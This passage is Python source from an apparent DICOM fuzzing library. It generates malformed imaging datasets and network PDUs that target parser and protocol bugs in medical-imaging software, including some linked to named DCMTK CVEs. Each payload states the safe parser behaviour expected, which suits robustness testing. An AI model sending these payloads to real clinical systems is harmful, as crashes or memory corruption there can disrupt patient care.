        sq_end = struct.pack('<HHI', 0xFFFE, 0xE0DD, 0)

        payload = b''
        for _ in range(depth):
            payload = sq_open + item_tag + payload + item_end + sq_end
        return AttackResult(
            name='sequence_depth_bomb',
            category='parser',
            payload=payload,
            description=f'Content Sequence nested {depth} levels deep, every '
                        'level undefined-length',
            expected_behavior='Parser should enforce a maximum nesting depth '
                              'rather than recurse per level',
            metadata={
                'depth': depth,
                'target_field': '(0040,A730) Content Sequence',
                'bug_class': 'unbounded-recursion',
                'coverage_scope': 'sequence-nesting-depth',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @staticmethod
    def explicit_vr_in_implicit_dataset() -> AttackResult:
        """Explicit-VR elements inside a dataset declared Implicit VR.

        Under Implicit VR the two bytes after the tag are the low half of a
        32-bit length, so a VR of 'SH' reads as length 0x00004853 - about 18 KB
        claimed from an element that carries 8.
        """
        payload = b''
        payload += struct.pack('<HHI', 0x0008, 0x0016, 26) + \
            SECONDARY_CAPTURE_SOP_CLASS_UID.encode('ascii')
        payload += struct.pack('<HH2sH', 0x0010, 0x0010, b'SH', 8) + b'Doe^John'
        payload += struct.pack('<HHI', 0x0010, 0x0020, 6) + b'ID0001'
        return AttackResult(
            name='explicit_vr_in_implicit_dataset',
            category='parser',
            payload=payload,
            description='Implicit VR dataset containing one explicitly-typed '
                        "element, whose VR bytes read as a ~18KB length",
            expected_behavior='Parser must bound each element length by the '
                              'remaining dataset rather than trusting it',
            metadata={
                'target_field': '(0010,0010) Patient Name',
                'bug_class': 'transfer-syntax-confusion',
                'coverage_scope': 'vr-encoding-confusion',
                'transfer_syntax': IMPLICIT_VR_LITTLE_ENDIAN_UID,
                'encoded_transfer_syntax': IMPLICIT_VR_LITTLE_ENDIAN_UID,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @staticmethod
    def byte_swapped_lengths() -> AttackResult:
        """Big-endian element headers inside a little-endian dataset.

        A length of 8 written big-endian reads as 0x0800 (2048) little-endian,
        so every element overruns; this reaches the same code as a genuine
        endianness misdetection without needing the peer to negotiate
        Explicit VR Big Endian.
        """
        payload = b''
        payload += struct.pack('>HH2sH', 0x0800, 0x0500, b'UI', 26) + \
            SECONDARY_CAPTURE_SOP_CLASS_UID.encode('ascii')
        payload += struct.pack('>HH2sH', 0x1000, 0x1000, b'PN', 8) + b'Doe^John'
        return AttackResult(
            name='byte_swapped_lengths',
            category='parser',
            payload=payload,
            description='Element headers encoded big-endian inside a dataset '
                        'declared little-endian',
            expected_behavior='Parser should fail on the resulting overruns '
                              'rather than read past the buffer',
            metadata={
                'bug_class': 'endianness-confusion',
                'coverage_scope': 'byte-order-confusion',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @staticmethod
    def group_length_mismatch() -> AttackResult:
        """A group length element that disagrees with the group it counts.

        Group length elements are retired but still parsed. Code that trusts
        one to size a group buffer, then copies the elements that actually
        follow, has a mismatch to exploit in either direction.
        """
        group_body = struct.pack('<HH2sH', 0x0010, 0x0010, b'PN', 8) + b'Doe^John'
        group_body += struct.pack('<HH2sH', 0x0010, 0x0020, b'LO', 6) + b'ID0001'
        payload = struct.pack('<HH2sHI', 0x0010, 0x0000, b'UL', 4, 0xFFFFFF00)
        payload += group_body
        return AttackResult(
            name='group_length_mismatch',
            category='parser',
            payload=payload,
            description=f'(0010,0000) Group Length claims 0xFFFFFF00 bytes; the '
                        f'group holds {len(group_body)}',
            expected_behavior='Parser should ignore or re-derive group length, '
                              'never size an allocation or copy from it',
            metadata={
                'target_field': '(0010,0000) Group Length',
                'declared_length': 0xFFFFFF00,
                'actual_length': len(group_body),
                'bug_class': 'length-vs-content-mismatch',
                'coverage_scope': 'group-length-handling',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @staticmethod
    def odd_length_values() -> AttackResult:
        """Odd-length values, which PS3.5 7.1.1 forbids.

        Every DICOM value is even-length; readers that assume it and step in
        two-byte units lose tag alignment for the rest of the dataset, so each
        subsequent element is read from the middle of the previous one.
        """
        payload = b''
        payload += struct.pack('<HH2sH', 0x0010, 0x0010, b'PN', 7) + b'Doe^Joh'
        payload += struct.pack('<HH2sH', 0x0010, 0x0020, b'LO', 5) + b'ID001'
        payload += struct.pack('<HH2sH', 0x0008, 0x0060, b'CS', 3) + b'CTX'
        return AttackResult(
            name='odd_length_values',
            category='parser',
            payload=payload,
            description='Three consecutive elements with odd value lengths '
                        '(PS3.5 7.1.1 requires even padding)',
            expected_behavior='Parser should reject odd lengths or realign '
                              'without misreading the following elements',
            metadata={
                'bug_class': 'alignment-desync',
                'coverage_scope': 'value-length-parity',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @staticmethod
    def sequence_delimiter_in_defined_length() -> AttackResult:
        """Sequence Delimitation Item inside a defined-length sequence.

        PS3.5 7.5 uses a delimiter only when the length is undefined. Here the
        sequence declares its length *and* carries a delimiter, so a parser
        that stops at whichever it sees first will disagree with one that
        honors the other about where the sequence ends.
        """
        item_body = struct.pack('<HH2sH', 0x0008, 0x0060, b'CS', 2) + b'OT'
        item = struct.pack('<HHI', 0xFFFE, 0xE000, len(item_body)) + item_body
        delimiter = struct.pack('<HHI', 0xFFFE, 0xE0DD, 0)
        trailing = struct.pack('<HH2sH', 0x0010, 0x0010, b'PN', 8) + b'Doe^John'
        sq_body = item + delimiter + trailing
        payload = struct.pack('<HH2sHI', 0x0040, 0xA730, b'SQ', 0, len(sq_body)) + sq_body
        return AttackResult(
            name='sequence_delimiter_in_defined_length',
            category='parser',
            payload=payload,
            description='Defined-length sequence also carries a Sequence '
                        'Delimitation Item, so its end is ambiguous',
            expected_behavior='Parser should honor the defined length '
                              'consistently and not resume outside the sequence',
            metadata={
                'target_field': '(0040,A730) Content Sequence',
                'bug_class': 'sequence-boundary-ambiguity',
                'coverage_scope': 'sequence-delimitation',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @staticmethod
    def private_creator_block_collision() -> AttackResult:
        """Two private creators claiming the same reserved block.

        PS3.5 7.8.1 gives each creator an exclusive block of 256 elements.
        Two creators reserving 0x0010 means the elements in that block belong
        to whichever the parser bound last, so a private element can be
        attributed to the wrong vendor's handler.
        """
        payload = b''
        payload += struct.pack('<HH2sH', 0x0009, 0x0010, b'LO', 8) + b'VENDOR_A'
        payload += struct.pack('<HH2sH', 0x0009, 0x0010, b'LO', 8) + b'VENDOR_B'
        payload += struct.pack('<HH2sHI', 0x0009, 0x1001, b'OB', 0, 4) + b'\xde\xad\xbe\xef'
        return AttackResult(
            name='private_creator_block_collision',
            category='parser',
            payload=payload,
            description='Two private creators reserve block 0x0010 of group '
                        '0x0009; one private element then follows',
            expected_behavior='Parser should reject the duplicate reservation '
                              'rather than silently rebind the block',
            metadata={
                'target_field': '(0009,0010) Private Creator',
                'bug_class': 'private-block-rebinding',
                'coverage_scope': 'private-creator-reservation',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @staticmethod
    def explicit_vr_dictionary_type_confusion() -> AttackResult:
        """Standard sequence/numeric tags encoded with wrong Explicit VRs.

        In DCMTK 3.6.6 (dcobject.cc:50), ``dcmPreferVRFromDataDictionary``
        defaults to ``OFFalse``: ``DcmItem::readTagAndLength`` trusts the
        2-byte VR sent on the wire and instantiates the corresponding
        ``DcmElement`` subclass (e.g. ``DcmLongString`` for ``LO``). Any
        downstream consumer that looks up a known tag via ``search()`` or
        ``findAndGetElement()`` and performs an unchecked C-style cast to
        ``DcmSequenceOfItems*`` or ``DcmUnsignedShort*`` triggers CWE-843
        type confusion.
        """
        payload = b''.join([
            Element(0x0008, 0x0016, 'UI', SECONDARY_CAPTURE_SOP_CLASS_UID).encode(),
            Element(0x0008, 0x0018, 'UI', '1.2.3.4.5').encode(),
            Element.raw(0x00081115, b'LO', b'NOT_A_SEQUENCE').encode(),
            Element.raw(0x00081140, b'LO', b'NOT_AN_IMAGE_SEQ').encode(),
            Element.raw(0x00280010, b'LO', b'NOT_UINT16').encode(),
            Element.raw(0x00280011, b'LO', b'NOT_UINT16').encode(),
            Element.raw(0x00283010, b'LO', b'NOT_VOI_LUT_SQ').encode(),
        ])
        return AttackResult(
            name='explicit_vr_dictionary_type_confusion',
            category='parser',
            payload=payload,
            description='Standard sequence/numeric tags ((0008,1115), '
                        '(0008,1140), (0028,0010), (0028,0011), (0028,3010)) '
                        'encoded with Explicit VR LO to probe unchecked '
                        'DcmElement subclass casts when '
                        'dcmPreferVRFromDataDictionary is OFFalse',
            expected_behavior='Parser and consumers must check element VR/ident() '
                              'before downcasting DcmElement pointers',
            metadata={
                'target_field': '(0008,1115)/(0028,0010)/(0028,3010)',
                'bug_class': 'type-confusion',
                'coverage_scope': 'explicit-vr-vs-dictionary-type',
                'cve_related': 'CVE-2024-28130',
                'transfer_syntax': EXPLICIT_VR_LITTLE_ENDIAN_UID,
                'encoded_transfer_syntax': EXPLICIT_VR_LITTLE_ENDIAN_UID,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @staticmethod
    def functional_group_path_nonleaf_confusion() -> AttackResult:
        """SharedFunctionalGroupsSequence (5200,9229) paths with non-leaf / wrong-VR nodes.

        Targets ``DcmTreeNode::readValues`` (``DcmPathProcessor::findOrCreatePath``)
        when evaluating configured ``InstanceType3Paths`` such as
        ``SharedFunctionalGroupsSequence[0].CTAcquisitionDetailsSequence[0].GantryDetectorTilt``
        and ``SharedFunctionalGroupsSequence[0].PixelMeasuresSequence[0].SliceThickness``.
        Encoding leaf target ``(0018,1120) GantryDetectorTilt`` as an ``SQ``
        (``!obj->isLeaf()``) and intermediate sequence ``(0028,9110)`` as ``LO``
        exercises the non-leaf and path-mismatch branches in ``DcmTreeNode.cpp``.
        """
        empty_sq = struct.pack('<HH2sHI', 0x0018, 0x1120, b'SQ', 0, 0)
        ct_acq_item = struct.pack('<HHI', 0xFFFE, 0xE000, len(empty_sq)) + empty_sq
        ct_acq_sq = (struct.pack('<HH2sHI', 0x0018, 0x9321, b'SQ', 0, len(ct_acq_item))
                     + ct_acq_item)
        pix_meas_lo = Element.raw(0x00289110, b'LO', b'NOT_A_SEQUENCE').encode()
        voi_win_sq = struct.pack('<HH2sHI', 0x0028, 0x1050, b'SQ', 0, 0)
        voi_item = struct.pack('<HHI', 0xFFFE, 0xE000, len(voi_win_sq)) + voi_win_sq
        frame_voi_sq = (struct.pack('<HH2sHI', 0x0028, 0x9132, b'SQ', 0, len(voi_item))
                        + voi_item)
        shared_body = ct_acq_sq + pix_meas_lo + frame_voi_sq
        shared_item = struct.pack('<HHI', 0xFFFE, 0xE000, len(shared_body)) + shared_body
        shared_sq = (struct.pack('<HH2sHI', 0x5200, 0x9229, b'SQ', 0, len(shared_item))
                     + shared_item)
        payload = b''.join([
            Element(0x0008, 0x0016, 'UI', SECONDARY_CAPTURE_SOP_CLASS_UID).encode(),
            Element(0x0008, 0x0018, 'UI', '1.2.3.4.5').encode(),
            Element(0x0008, 0x0060, 'CS', 'CT').encode(),
            Element(0x0010, 0x0010, 'PN', 'Path^NonLeaf').encode(),
            Element(0x0010, 0x0020, 'LO', 'PATH001').encode(),
            Element(0x0020, 0x000D, 'UI', '1.2.3.4.5.1').encode(),
            Element(0x0020, 0x000E, 'UI', '1.2.3.4.5.2').encode(),
            shared_sq,
        ])
        return AttackResult(
            name='functional_group_path_nonleaf_confusion',
            category='parser',
            payload=payload,
            description='SharedFunctionalGroupsSequence (5200,9229) with '
                        'non-leaf SQ at (0018,1120)/(0028,1050) and scalar LO '
                        'at (0028,9110) PixelMeasuresSequence',
            expected_behavior='DcmPathProcessor/DcmTreeNode must null-check '
                              'and reject non-leaf or non-sequence path nodes',
            metadata={
                'target_field': '(5200,9229) SharedFunctionalGroupsSequence',
                'bug_class': 'non-leaf-sequence-path',
                'coverage_scope': 'dcmpathprocessor-functional-groups',
                'transfer_syntax': EXPLICIT_VR_LITTLE_ENDIAN_UID,
                'encoded_transfer_syntax': EXPLICIT_VR_LITTLE_ENDIAN_UID,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @staticmethod
    def missing_or_wrong_vr_image_dimensions() -> AttackResult:
        """Image dataset where Rows/Columns/BitsAllocated use string VR LO.

        In DICOM volume readers using DCMTK,
        ``unsigned short rows, cols, samplesPerPixel, bitsAllocated;`` are
        uninitialized stack variables populated via ``ds->findAndGetUint16(...)``
        without checking the return ``OFCondition``. Encoding ``(0028,0010)`` and
        ``(0028,0011)`` with VR ``LO`` makes ``findAndGetUint16`` fail while
        ``tagExistsWithValue`` still returns ``OFTrue``.
        """
        payload = b''.join([
            Element(0x0008, 0x0016, 'UI', CT_IMAGE_STORAGE_SOP_CLASS_UID).encode(),
            Element(0x0008, 0x0018, 'UI', '1.2.3.4.5').encode(),
            Element(0x0008, 0x0060, 'CS', 'CT').encode(),
            Element(0x0010, 0x0010, 'PN', 'Uninit^Dims').encode(),
            Element(0x0010, 0x0020, 'LO', 'UNINIT01').encode(),
            Element(0x0020, 0x000D, 'UI', '1.2.3.4.5.1').encode(),
            Element(0x0020, 0x000E, 'UI', '1.2.3.4.5.2').encode(),
            Element(0x0028, 0x0002, 'US', 1).encode(),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2').encode(),
            Element.raw(0x00280010, b'LO', b'512 ').encode(),
            Element.raw(0x00280011, b'LO', b'512 ').encode(),
            Element(0x0028, 0x0100, 'US', 16).encode(),
            Element(0x0028, 0x0101, 'US', 16).encode(),
            Element(0x0028, 0x0102, 'US', 15).encode(),
            Element(0x0028, 0x0103, 'US', 0).encode(),
            Element.raw(0x7FE00010, b'OW', b'\x00' * 32).encode(),
        ])
        return AttackResult(
            name='missing_or_wrong_vr_image_dimensions',
            category='parser',
            payload=payload,
            description='Image dataset with (0028,0010) Rows and (0028,0011) '
                        'Columns encoded as VR LO so findAndGetUint16 leaves '
                        'stack dimensions uninitialized',
            expected_behavior='Volume builder must check findAndGetUint16 '
                              'return status and initialize stack dimensions',
            metadata={
                'target_field': '(0028,0010)/(0028,0011) Rows/Columns',
                'bug_class': 'uninitialized-stack-variable',
                'coverage_scope': 'unchecked-findandgetuint16-dimensions',
                'transfer_syntax': EXPLICIT_VR_LITTLE_ENDIAN_UID,
                'encoded_transfer_syntax': EXPLICIT_VR_LITTLE_ENDIAN_UID,
                'sop_class_uid': CT_IMAGE_STORAGE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @staticmethod
    def charset_iconv_fallback_and_escape_truncation() -> AttackResult:
        """Multi-valued ISO-2022 SpecificCharacterSet with invalid byte sequences.

        When ``dset->convertCharacterSet(charset, "ISO_IR 192", ...)`` fails in
        a DICOM scanner or C-FIND handler, ignoring the error can pass raw
        invalid byte sequences into UTF-8 conversion and database insertion.
        """
        bad_text = b'\x1b$B\xff\xfe\x80\xc0\xaf\x00Hidden^AfterNul'
        payload = b''.join([
            Element(0x0008, 0x0005, 'CS', 'ISO 2022 IR 13\\ISO 2022 IR 87').encode(),
            Element(0x0008, 0x0016, 'UI', SECONDARY_CAPTURE_SOP_CLASS_UID).encode(),
            Element(0x0008, 0x0018, 'UI', '1.2.3.4.5').encode(),
            Element(0x0008, 0x0060, 'CS', 'OT').encode(),
            Element.raw(0x00081030, b'LO', bad_text).encode(),
            Element.raw(0x0008103E, b'LO', bad_text).encode(),
            Element.raw(0x00100010, b'PN', bad_text).encode(),
            Element(0x0010, 0x0020, 'LO', 'CHARSET01').encode(),
            Element(0x0020, 0x000D, 'UI', '1.2.3.4.5.1').encode(),
            Element(0x0020, 0x000E, 'UI', '1.2.3.4.5.2').encode(),
        ])
        return AttackResult(
            name='charset_iconv_fallback_and_escape_truncation',
            category='parser',
            payload=payload,
            description='ISO 2022 IR 13\\ISO 2022 IR 87 SpecificCharacterSet '
                        'with ill-formed escape/UTF-8 bytes and embedded NUL',
            expected_behavior='Scanner/SCP must handle failed character-set '
                              'conversion without truncation or invalid UTF-8 DB writes',
            metadata={
                'target_field': '(0008,0005) SpecificCharacterSet',
                'bug_class': 'charset-fallback-confusion',
                'coverage_scope': 'iconv-to-boost-locale-fallback',
                'transfer_syntax': EXPLICIT_VR_LITTLE_ENDIAN_UID,
                'encoded_transfer_syntax': EXPLICIT_VR_LITTLE_ENDIAN_UID,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @classmethod
    def all(cls) -> Generator[AttackResult, None, None]:
        """Yield every parser attack payload."""
        yield cls.invalid_vr()
        yield cls.length_overflow()
        yield cls.length_underflow()
        yield cls.undefined_length_abuse()
        yield cls.sequence_bomb()
        yield cls.tag_out_of_order()
        yield cls.duplicate_tag()
        yield cls.null_in_string()
        yield cls.format_string_injection()
        yield cls.path_traversal_in_string()
        yield cls.unicode_expansion()
        yield cls.sequence_depth_bomb()
        yield cls.explicit_vr_in_implicit_dataset()
        yield cls.byte_swapped_lengths()
        yield cls.group_length_mismatch()
        yield cls.odd_length_values()
        yield cls.sequence_delimiter_in_defined_length()
        yield cls.private_creator_block_collision()
        yield cls.explicit_vr_dictionary_type_confusion()
        yield cls.functional_group_path_nonleaf_confusion()
        yield cls.missing_or_wrong_vr_image_dimensions()
        yield cls.charset_iconv_fallback_and_escape_truncation()


# =============================================================================
# Protocol Attacks - Target DICOM network stack
# =============================================================================

class ProtocolAttacks:
    """
    Attacks targeting DICOM network protocol.

    Uses Scapy packets for full protocol control when available.
    All methods return AttackResult for a uniform interface.
    """

    @staticmethod
    def malformed_protocol_version(version: int = 0xFFFF) -> AttackResult:
        """A-ASSOCIATE-RQ with invalid protocol version."""
        pkt = DICOM() / A_ASSOCIATE_RQ(
            protocol_version=version,
            called_ae_title='TARGET',
            calling_ae_title='ATTACKER',
        )
        payload = raw(pkt)
        return AttackResult(
            name='malformed_protocol_version',
            category='protocol',
            payload=payload,
            description=f'A-ASSOCIATE-RQ with protocol version {version:#x}',
            expected_behavior='Target should reject invalid version',
            metadata={'version': version},
        )

    @staticmethod
    def oversized_pdu(size: int = 0x100000) -> AttackResult:
        """PDU with declared length far exceeding data."""
        header = struct.pack('!BBL', 0x01, 0x00, size)
        body = b'X' * 100
        payload = header + body
        return AttackResult(
            name='oversized_pdu',
            category='protocol',
            payload=payload,
            description=f'PDU declares {size:#x} bytes, only 100 present',
            expected_behavior='Target should detect length mismatch',
            metadata={'declared_size': size,
                      'bug_class': 'pdu-length-overdeclared'},
        )

    @staticmethod
    def undersized_pdu() -> AttackResult:
        """PDU with declared length smaller than data."""
        header = struct.pack('!BBL', 0x01, 0x00, 10)
        body = b'X' * 1000
        payload = header + body
        return AttackResult(
            name='undersized_pdu',
            category='protocol',
            payload=payload,
            description='PDU declares 10 bytes, 1000 present',
            expected_behavior='Target should detect length mismatch',
            metadata={
                'coverage_scope': 'pdu-length-handling',
                'bug_class': 'length-vs-content-mismatch',
                'declared_length': 10, 'actual_length': 1000,
            },
        )

    @staticmethod
    def invalid_pdu_type(pdu_type: int = 0xFF) -> AttackResult:
        """PDU with unknown type code."""
        payload = struct.pack('!BBL', pdu_type, 0x00, 4) + b'\x00' * 4
        return AttackResult(
            name='invalid_pdu_type',
            category='protocol',
            payload=payload,
            description=f'PDU with unknown type {pdu_type:#x}',
            expected_behavior='Target should reject unknown PDU type',
            metadata={'pdu_type': pdu_type},
        )

    @staticmethod
    def truncated_association() -> AttackResult:
        """A-ASSOCIATE-RQ truncated mid-packet."""
        full = raw_associate_rq(
            'TARGET', 'ATTACKER', VERIFICATION_SOP_CLASS_UID)
        payload = full[:len(full) // 2]
        return AttackResult(
            name='truncated_association',
            category='protocol',
            payload=payload,
            description='A-ASSOCIATE-RQ truncated mid-packet',
            expected_behavior='Target should handle incomplete PDU',
            metadata={
                'coverage_scope': 'pdu-truncation',
                'bug_class': 'short-read',
            },
        )

    @staticmethod
    def pdata_without_association() -> AttackResult:
        """P-DATA-TF sent without prior association."""
        cmd = C_ECHO_RQ(message_id=1)
        pdv = PresentationDataValueItem(
            context_id=1,
            is_last=1, is_command=1,
            data=raw(cmd),
        )
        pkt = DICOM() / P_DATA_TF(pdv_items=[pdv])
        payload = raw(pkt)
        return AttackResult(
            name='pdata_without_association',
            category='protocol',
            payload=payload,
            description='P-DATA-TF without prior association',
            expected_behavior='Target should abort or ignore',
            metadata={
                'coverage_scope': 'association-state',
                'bug_class': 'unassociated-data',
            },
        )

    @staticmethod
    def double_association() -> AttackResult:
        """Two A-ASSOCIATE-RQ packets (second should fail).

        Uses a complete A-ASSOCIATE-RQ with Application Context, Presentation
        Context, and User Information so the peer accepts the first PDU and
        transitions to Sta6 before the second A-ASSOCIATE-RQ arrives.
        """
        pdu1 = raw_associate_rq(
            'TARGET', 'ATTACKER', VERIFICATION_SOP_CLASS_UID)
        pdu2 = pdu1
        return AttackResult(
            name='double_association',
            category='protocol',
            payload=pdu1 + pdu2,
            description='Two A-ASSOCIATE-RQ packets (second should fail)',
            expected_behavior='Target should reject second association',
            metadata={'steps': [pdu1, pdu2]},
        )

    @staticmethod
    def overlong_ae_title() -> AttackResult:
        """A-ASSOCIATE-RQ with AE title > 16 chars."""
        pkt = DICOM() / A_ASSOCIATE_RQ(
            called_ae_title=b'X' * 20,  # Should be max 16
            calling_ae_title='ATTACKER',
        )
        payload = raw(pkt)
        return AttackResult(
            name='overlong_ae_title',
            category='protocol',
            payload=payload,
            description='A-ASSOCIATE-RQ with AE title > 16 chars',
            expected_behavior='Target should reject overlong AE title',
            metadata={
                'coverage_scope': 'ae-title-handling',
                'bug_class': 'fixed-field-overflow',
                'target_field': 'Called AE Title',
            },
        )

    @staticmethod
    def null_ae_titles() -> AttackResult:
        """A-ASSOCIATE-RQ with null AE titles."""
        pkt = DICOM() / A_ASSOCIATE_RQ(
            called_ae_title=b'\x00' * 16,
            calling_ae_title=b'\x00' * 16,
        )
        payload = raw(pkt)
        return AttackResult(
            name='null_ae_titles',
            category='protocol',
            payload=payload,
            description='A-ASSOCIATE-RQ with null AE titles',
            expected_behavior='Target should reject null AE titles',
            metadata={
                'coverage_scope': 'ae-title-handling',
                'bug_class': 'empty-identity',
                'target_field': 'Called/Calling AE Title',
            },
        )

    @staticmethod
    def missing_application_context() -> AttackResult:
        """A-ASSOCIATE-RQ without Application Context item."""
        variable_items = [
            build_presentation_context_rq(1, VERIFICATION_SOP_CLASS_UID, [DEFAULT_TRANSFER_SYNTAX_UID]),
            build_user_information(max_pdu_length=16384),
        ]
        pkt = DICOM() / A_ASSOCIATE_RQ(
            called_ae_title='TARGET',
            calling_ae_title='ATTACKER',
            variable_items=variable_items,
        )
        payload = raw(pkt)
        return AttackResult(
            name='missing_application_context',
            category='protocol',
            payload=payload,
            description='A-ASSOCIATE-RQ without Application Context',
            expected_behavior='Target should reject missing context',
            metadata={
                'coverage_scope': 'association-variable-items',
                'bug_class': 'missing-mandatory-item',
            },
        )

    @staticmethod
    def duplicate_presentation_context_id() -> AttackResult:
        """A-ASSOCIATE-RQ with two Presentation Contexts using the same ID."""
        variable_items = raw_item(0x10, b'1.2.840.10008.3.1.1.1')
        variable_items += raw_presentation_context(
            CT_IMAGE_STORAGE_SOP_CLASS_UID, context_id=1)
        variable_items += raw_presentation_context(
            MR_IMAGE_STORAGE_SOP_CLASS_UID, context_id=1)
        variable_items += raw_user_information()
        payload = raw_associate_rq_with_items('STORESCP', 'C-SCARE-FZ', variable_items)
        return AttackResult(
            name='duplicate_presentation_context_id',
            category='protocol',
            payload=payload,
            description='A-ASSOCIATE-RQ reuses Presentation Context ID 1 for two SOP classes',
            expected_behavior='Target should reject duplicate presentation context IDs',
            metadata={'coverage_scope': 'association-presentation-context-id'},
        )

    @staticmethod
    def even_presentation_context_id() -> AttackResult:
        """A-ASSOCIATE-RQ with even Presentation Context ID."""
        payload = raw_associate_rq(
            'STORESCP', 'C-SCARE-FZ', CT_IMAGE_STORAGE_SOP_CLASS_UID,
            context_id=2)
        return AttackResult(
            name='even_presentation_context_id',
            category='protocol',
            payload=payload,
            description='A-ASSOCIATE-RQ uses even Presentation Context ID 2',
            expected_behavior='Target should reject non-odd presentation context IDs',
            metadata={'coverage_scope': 'association-presentation-context-id'},
        )

    @staticmethod
    def presentation_context_without_transfer_syntax() -> AttackResult:
        """A-ASSOCIATE-RQ with Abstract Syntax but no Transfer Syntax."""
        pc_payload = bytes([1, 0, 0, 0])
        pc_payload += raw_item(0x30, CT_IMAGE_STORAGE_SOP_CLASS_UID.encode('ascii'))
        variable_items = raw_item(0x10, b'1.2.840.10008.3.1.1.1')
        variable_items += raw_item(0x20, pc_payload)
        variable_items += raw_user_information()
        payload = raw_associate_rq_with_items('STORESCP', 'C-SCARE-FZ', variable_items)
        return AttackResult(
            name='presentation_context_without_transfer_syntax',
            category='protocol',
            payload=payload,
            description='A-ASSOCIATE-RQ Storage context has no Transfer Syntax item',
            expected_behavior='Target should reject incomplete presentation context',
            metadata={'coverage_scope': 'association-presentation-context-items'},
        )

    @staticmethod
    def tiny_max_pdu_length() -> AttackResult:
        """A-ASSOCIATE-RQ negotiates an impractically tiny Max PDU Length."""
        user_info = raw_item(0x51, struct.pack('!I', 1))
        payload = raw_associate_rq(
            'STORESCP', 'C-SCARE-FZ', CT_IMAGE_STORAGE_SOP_CLASS_UID,
            user_info_payload=user_info)
        return AttackResult(
            name='tiny_max_pdu_length',
            category='protocol',
            payload=payload,
            description='A-ASSOCIATE-RQ offers Maximum Length of one byte',
            expected_behavior='Target should reject or safely clamp tiny Max PDU Length',
            metadata={'coverage_scope': 'association-user-information'},
        )

    @staticmethod
    def pdu_length_mismatch(inflate_by: int = 10000) -> AttackResult:
        """A-ASSOCIATE-RQ with length field inflated."""
        pdu = raw_associate_rq(
            'TARGET', 'ATTACKER', VERIFICATION_SOP_CLASS_UID)

        actual_len = struct.unpack('!I', pdu[2:6])[0]
        payload = pdu[:2] + struct.pack('!I', actual_len + inflate_by) + pdu[6:]
        return AttackResult(
            name='pdu_length_mismatch',
            category='protocol',
            payload=payload,
            description=f'PDU length inflated by {inflate_by}',
            expected_behavior='Target should detect length mismatch',
            metadata={'inflate_by': inflate_by,
                      'bug_class': 'pdu-length-overdeclared'},
        )

    @staticmethod
    def abort_injection() -> AttackResult:
        """A-ABORT packet for injecting mid-session."""
        pkt = DICOM() / A_ABORT(source=0, reason_diag=0)
        payload = raw(pkt)
        return AttackResult(
            name='abort_injection',
            category='protocol',
            payload=payload,
            description='A-ABORT packet for mid-session injection',
            expected_behavior='Target should handle abort cleanly',
            metadata={
                'coverage_scope': 'association-teardown',
                'bug_class': 'unsolicited-abort',
            },
        )

    @staticmethod
    def wrong_context_id(context_id: int = 255) -> AttackResult:
        """P-DATA-TF with non-negotiated context ID."""
        cmd = C_ECHO_RQ(message_id=1)
        pdv = PresentationDataValueItem(
            context_id=context_id,
            is_last=1, is_command=1,
            data=raw(cmd),
        )
        pkt = DICOM() / P_DATA_TF(pdv_items=[pdv])
        payload = raw(pkt)
        return AttackResult(
            name='wrong_context_id',
            category='protocol',
            payload=payload,
            description=f'P-DATA-TF with context ID {context_id}',
            expected_behavior='Target should reject unknown context',
            metadata={'context_id': context_id},
        )

    @staticmethod
    def invalid_command_field() -> AttackResult:
        """DIMSE command with invalid command field (0xDEAD).

        Black-box analogue of the invalid-DIMSE-message segfault class:
        CVE-2024-34509 (dcmdata command-set parsing) and CVE-2024-34508
        (dcmnet DIMSE_parseCmdObject). Framed inside an established
        association sequence (A-ASSOCIATE-RQ -> P-DATA-TF -> A-RELEASE-RQ)
        so the PDU passes DUL Sta6 and reaches DIMSE_receiveCommand.
        """
        assoc = raw_associate_rq(
            'TARGET', 'ATTACKER', CT_IMAGE_STORAGE_SOP_CLASS_UID)
        cmd = C_STORE_RQ(
            affected_sop_class_uid=CT_IMAGE_STORAGE_SOP_CLASS_UID,
            affected_sop_instance_uid='1.2.3.4.5',
            message_id=1,
        )
        cmd.command_field = 0xDEAD  # Invalid!
        pdv = PresentationDataValueItem(
            context_id=1, is_last=1, is_command=1, data=raw(cmd),
        )
        pdata = raw(DICOM() / P_DATA_TF(pdv_items=[pdv]))
        release = raw_release_rq()
        steps = [assoc, pdata, release]
        return AttackResult(
            name='invalid_command_field',
            category='protocol',
            payload=b''.join(steps),
            description='DIMSE command with invalid field 0xDEAD after association',
            expected_behavior='Target should reject invalid command without crashing',
            metadata={'cve': 'CVE-2024-34509', 'related_cve': 'CVE-2024-34508',
                      'steps': steps},
        )

    @classmethod
    def all(cls) -> Generator[AttackResult, None, None]:
        """Yield every protocol attack payload."""
        yield cls.malformed_protocol_version()
        yield cls.oversized_pdu()
        yield cls.undersized_pdu()
        yield cls.invalid_pdu_type()
        yield cls.truncated_association()
        yield cls.pdata_without_association()
        yield cls.double_association()
        yield cls.overlong_ae_title()
        yield cls.null_ae_titles()
        yield cls.missing_application_context()
        yield cls.duplicate_presentation_context_id()
        yield cls.even_presentation_context_id()
        yield cls.presentation_context_without_transfer_syntax()
        yield cls.tiny_max_pdu_length()
        yield cls.pdu_length_mismatch()
        yield cls.abort_injection()
        yield cls.wrong_context_id()
